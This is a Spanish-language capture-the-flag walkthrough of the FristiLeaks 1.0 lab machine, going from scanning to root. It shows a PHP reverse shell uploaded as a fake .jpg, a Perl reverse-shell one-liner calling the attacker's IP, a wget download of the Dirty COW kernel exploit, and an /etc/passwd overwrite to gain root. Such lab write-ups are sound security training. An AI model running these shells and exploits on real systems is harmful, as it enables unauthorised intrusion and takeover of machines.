Con un primer escaneo vemos que solo tiene abierto el puerto 80:

	root@kali:~# nmap -A  172.31.255.108
	Starting Nmap 7.70 ( https://nmap.org ) at 2018-12-30 19:33 CET
	Nmap scan report for 172.31.255.108
	Host is up (0.00052s latency).
	Not shown: 999 filtered ports
	PORT   STATE SERVICE VERSION
	80/tcp open  http    Apache httpd 2.2.15 ((CentOS) DAV/2 PHP/5.3.3)
	| http-methods: 
	|_  Potentially risky methods: TRACE
	| http-robots.txt: 3 disallowed entries 
	|_/cola /sisi /beer
	|_http-server-header: Apache/2.2.15 (CentOS) DAV/2 PHP/5.3.3
	|_http-title: Site doesn't have a title (text/html; charset=UTF-8).
	MAC Address: 08:00:27:A5:A6:76 (Oracle VirtualBox virtual NIC)
	Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
	Device type: general purpose
	Running: Linux 2.6.X|3.X
	OS CPE: cpe:/o:linux:linux_kernel:2.6 cpe:/o:linux:linux_kernel:3
	OS details: Linux 2.6.32 - 3.10, Linux 2.6.32 - 3.13
	Network Distance: 1 hop

	TRACEROUTE
	HOP RTT     ADDRESS
	1   0.52 ms 172.31.255.108

	OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
	Nmap done: 1 IP address (1 host up) scanned in 12.87 seconds


	root@kali:~# nmap -p- 172.31.255.108

	Not shown: 65534 filtered ports
	PORT   STATE SERVICE
	80/tcp open  http
	MAC Address: 08:00:27:A5:A6:76 (Oracle VirtualBox virtual NIC)

	root@kali:/usr/local/src/Osmedeus# ./osmedeus.py -m dir -t http://172.31.255.108



	http://172.31.255.108/
	http://172.31.255.108/sisi/
	http://172.31.255.108/cola/
	http://172.31.255.108/beer/


Con nikto escaneamos las posibles vulnerabilidades a nivel del servidor web:

	root@kali:/usr/local/src/Osmedeus# nikto --host 172.31.255.108
	- Nikto v2.1.6
	---------------------------------------------------------------------------
	+ Target IP:          172.31.255.108
	+ Target Hostname:    172.31.255.108
	+ Target Port:        80
	+ Start Time:         2018-12-30 19:36:39 (GMT1)
	---------------------------------------------------------------------------
	+ Server: Apache/2.2.15 (CentOS) DAV/2 PHP/5.3.3
	+ Server leaks inodes via ETags, header found with file /, inode: 12722, size: 703, mtime: Tue Nov 17 19:45:47 2015
	+ The anti-clickjacking X-Frame-Options header is not present.
	+ The X-XSS-Protection header is not defined. This header can hint to the user agent to protect against some forms of XSS
	+ The X-Content-Type-Options header is not set. This could allow the user agent to render the content of the site in a different fashion to the MIME type
	+ Entry '/cola/' in robots.txt returned a non-forbidden or redirect HTTP code (200)
	+ Entry '/sisi/' in robots.txt returned a non-forbidden or redirect HTTP code (200)
	+ Entry '/beer/' in robots.txt returned a non-forbidden or redirect HTTP code (200)
	+ "robots.txt" contains 3 entries which should be manually viewed.
	+ PHP/5.3.3 appears to be outdated (current is at least 5.6.9). PHP 5.5.25 and 5.4.41 are also current.
	+ Apache/2.2.15 appears to be outdated (current is at least Apache/2.4.12). Apache 2.0.65 (final release) and 2.2.29 are also current.
	+ Allowed HTTP Methods: GET, HEAD, POST, OPTIONS, TRACE 
	+ OSVDB-877: HTTP TRACE method is active, suggesting the host is vulnerable to XST
	+ OSVDB-3268: /icons/: Directory indexing found.
	+ OSVDB-3268: /images/: Directory indexing found.
	+ OSVDB-3268: /images/?pattern=/etc/*&sort=name: Directory indexing found.
	+ OSVDB-3233: /icons/README: Apache default file found.
	+ 8352 requests: 0 error(s) and 16 item(s) reported on remote host
	+ End Time:           2018-12-30 19:37:43 (GMT1) (64 seconds)
	---------------------------------------------------------------------------
	+ 1 host(s) tested


En los 3 directorios cola, sisii y beer aparece un meme:

	http://172.31.255.108/cola/

Si intentamos acceder a /friski nos aparece un portal web para hacer login:

	http://172.31.255.108/fristi/

En el código fuente encontramos lo siguiente:

	<!-- 
	TODO:
	We need to clean this up for production. I left some junk in here to make testing easier.

	- by eezeepz
	-->

También encontramos también un código base 64:

	iVBORw0KGgoAAAANSUhEUgAAAW0AAABLCAIAAAA04UHqAAAAAXNSR0IArs4c6QAAAARnQU1BAACx
	jwv8YQUAAAAJcEhZcwAADsMAAA7DAcdvqGQAAARSSURBVHhe7dlRdtsgEIVhr8sL8nqymmwmi0kl
	S0iAQGY0Nb01//dWSQyTgdxz2t5+AcCHHAHgRY4A8CJHAHiRIwC8yBEAXuQIAC9yBIAXOQLAixw
	B4EWOAPAiRwB4kSMAvMgRAF7kCAAvcgSAFzkCwIscAeBFjgDwIkcAeJEjALzIEQBe5AgAL5kc+f
	m63yaP7/XP/5RUM2jx7iMz1ZdqpguZHPl+zJO53b9+1gd/0TL2Wull5+RMpJq5tMTkE1paHlVXJJ
	Zv7/d5i6qse0t9rWa6UMsR1+WrORl72DbdWKqZS0tMPqGl8LRhzyWjWkTFDPXFmulC7e81bxnNOvb
	DpYzOMN1WqplLS0w+oaXwomXXtfhL8e6W+lrNdDFujoQNJ9XbKtHMpSUmn9BSeGf51bUcr6W+VjNd
	jJQjcelwepPCjlLNXFpi8gktXfnVtYSd6UpINdPFCDlyKB3dyPLpSTVzZYnJR7R0WHEiFGv5NrDU
	12qmC/1/Zz2ZWXi1abli0aLqjZdq5sqSxUgtWY7syq+u6UpINdOFeI5ENygbTfj+qDbc+QpG9c5
	uvFQzV5aM15LlyMrfnrPU12qmC+Ucqd+g6E1JNsX16/i/6BtvvEQzF5YM2JLhyMLz4sNNtp/pSkg1
	04VajmwziEdZvmSz9E0YbzbI/FSycgVSzZiXDNmS4cjCni+kLRnqizXThUqOhEkso2k5pGy00aLq
	i1n+skSqGfOSIVsKC5Zv4+XH36vQzbl0V0t9rWb6EMyRaLLp+Bbhy31k8SBbjqpUNSHVjHXJmC2Fg
	tOH0drysrz404sdLPW1mulDLUdSpdEsk5vf5Gtqg1xnfX88tu/PZy7VjHXJmC21H9lWvBBfdZb6Ws
	30oZ0jk3y+pQ9fnEG4lNOco9UnY5dqxrhk0JZKezwdNwqfnv6AOUN9sWb6UMyR5zT2B+lwDh++Fl
	3K/U+z2uFJNWNcMmhLzUe2v6n/dAWG+mLN9KGWI9EcKsMJl6o6+ecH8dv0Uu4PnkqDl2rGuiS8HK
	ul9iMrFG9gqa/VTB8qORLuSTqF7fYU7tgsn/4+zfhV6aiiIsczlGrGvGTIlsLLhiPbnh6KnLDU12q
	mD+0cKQ8nunpVcZ21Rj7erEz0WqoZ+5IRW1oXNB3Z/vBMWulSfYlm+hDLkcIAtuHEUzu/l9l867X34
	rPtA6lmLi0ZrqX6gu37aIukRkVaylRfqpk+9HNkH85hNocTKC4P31Vebhd8fy/VzOTCkqeBWlrrFhe
	EPdMjO3SSys7XVF+qmT5UcmT9+Ss//fyyOLU3kWoGLd59ZKb6Us10IZMjAP5b5AgAL3IEgBc5AsCLH
	AHgRY4A8CJHAHiRIwC8yBEAXuQIAC9yBIAXOQLAixwB4EWOAPAiRwB4kSMAvMgRAF7kCAAvcgSAFzk
	CwIscAeBFjgDwIkcAeJEjALzIEQBe5AgAL3IEgBc5AsCLHAHgRY4A8Pn9/QNa7zik1qtycQAAAABJR
	U5ErkJggg==


Que si lo convertimos de base64 a imagen:

	keKkeKKeKKeKkEkkEk


Introducimos los siguientes datos para hacer login:

	eezeepz
	keKkeKKeKKeKkEkkEk

Y nos aparece una web para poder subir un archivo:

	Login successful
	upload file

Utilizaremos la siguiente reverse shell de php:

	http://pentestmonkey.net/tools/web-shells/php-reverse-shell

Una vez descargada modificamos el archivo php, en ip pondremos la IP de nuestro Kali (máquina atacante)

	$ip = '172.31.255.129';  // CHANGE THIS
	$port = 8080;       // CHANGE THIS

Ahora cambiamos la extensión del archivo a jpg:

	# cp php-reverse-shell.php shell100.php.jpg

Una vez hemos subido el archivo nos aparecerá lo siguiente:

	Uploading, please wait
	The file has been uploaded to /uploads 

Ahora abrimos una sesión de netcat en nuestra máquina atacante (kali):

	root@kali:/usr/local/src# nc -v -n -l -p 8080
	listening on [any] 8080 ...

Accedemos vía web a la ruta del archivo:

	http://172.31.255.108/fristi/uploads/shell100.php.jpg

Y aparecerá en nuestro netcat una sesión de shell:

	root@kali:/usr/local/src# nc -v -n -l -p 8080
	listening on [any] 8080 ..
	connect to [172.31.255.129] from (UNKNOWN) [172.31.255.108] 46098
	Linux localhost.localdomain 2.6.32-573.8.1.el6.x86_64 #1 SMP Tue Nov 10 18:01:38 UTC 2015 x86_64 x86_64 x86_64 GNU/Linux
	 16:26:39 up  2:55,  0 users,  load average: 0.00, 0.00, 0.00
	USER     TTY      FROM              LOGIN@   IDLE   JCPU   PCPU WHAT
	uid=48(apache) gid=48(apache) groups=48(apache)
	sh: no job control in this shell
	sh-4.1$ 
	sh-4.1$ 
	sh-4.1$ 
	sh-4.1$ 

Ya tenemos una shell con el usuario web apache:

	sh-4.1$ iidd
	uid=48(apache) gid=48(apache) groups=48(apache)

Verificamos la versión del kernel:

	uname -a
	Linux localhost.localdomain 2.6.32-573.8.1.el6.x86_64 #1 SMP Tue Nov 10 18:01:38 UTC 2015 x86_64 x86_64 x86_64 GNU/Linux

Descargamos el exploit:

	cd /tmp
	wget https://www.exploit-db.com/exploits/40839

Compilamos:

	mv 40839 40839.c
	gcc -pthread 40839.c -o dirty -lcrypt


Ejecutamos el exploit

	bash-4.1$ ./dirty
	./dirty
	/etc/passwd successfully backed up to /tmp/passwd.bak
	Please enter the new password: 1234

	Complete line:
	firefart:fionu3giiS71.:0:0:pwned:/root:/bin/bash

	mmap: 7feec8b53000

Abrimos una nueva reverse shell, ya que con la que hemos abierto con el archivo PHP no la reconoce como una TTY:

Máquina atacante

	root@kali:~# nc -vlp 8020
	listening on [any] 8020 ...
	172.31.255.108: inverse host lookup failed: Unknown host
	connect to [172.31.255.129] from (UNKNOWN) [172.31.255.108] 46946
	python -c 'import pty;pty.spawn("/bin/sh")'
	sh-4.1$ 

Maquina victima
	
	perl -MIO -e '$p=fork;exit,if($p);$c=new IO::Socket::INET(PeerAddr,"172.31.255.129:8020");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;'

Ahora iniciamos sesión con el usuario firefart y ya tenemos acceso root:

	sh-4.1$ su - firefart
	su - firefart
	Password: 1234

	[firefart@localhost ~]# 
	[firefart@localhost ~]# id
	id
	uid=0(firefart) gid=0(root) groups=0(root)
	[firefart@localhost ~]# 

Ya podemos leer la ultima bandera:

	[firefart@localhost ~]# cat fristileaks_secrets.txt
	cat fristileaks_secrets.txt
	Congratulations on beating FristiLeaks 1.0 by Ar0xA [https://tldr.nu]

	I wonder if you beat it in the maximum 4 hours it's supposed to take!

	Shoutout to people of #fristileaks (twitter) and #vulnhub (FreeNode)


	Flag: Y0u_kn0w_y0u_l0ve_fr1st1


